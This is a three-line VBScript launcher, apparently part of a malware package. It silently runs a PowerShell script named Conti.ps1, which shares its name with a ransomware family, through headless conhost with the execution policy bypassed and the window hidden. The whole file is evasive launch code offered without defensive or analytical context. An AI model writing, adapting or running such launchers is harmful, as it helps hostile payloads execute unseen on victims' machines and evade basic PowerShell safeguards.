Set sh = CreateObject("WScript.Shell")
d = CreateObject("Scripting.FileSystemObject").GetParentFolderName(WScript.ScriptFullName)
sh.Run "conhost.exe --headless powershell.exe -NoProfile -STA -ExecutionPolicy Bypass -WindowStyle Hidden -File """ & d & "\Conti.ps1""", 0, False
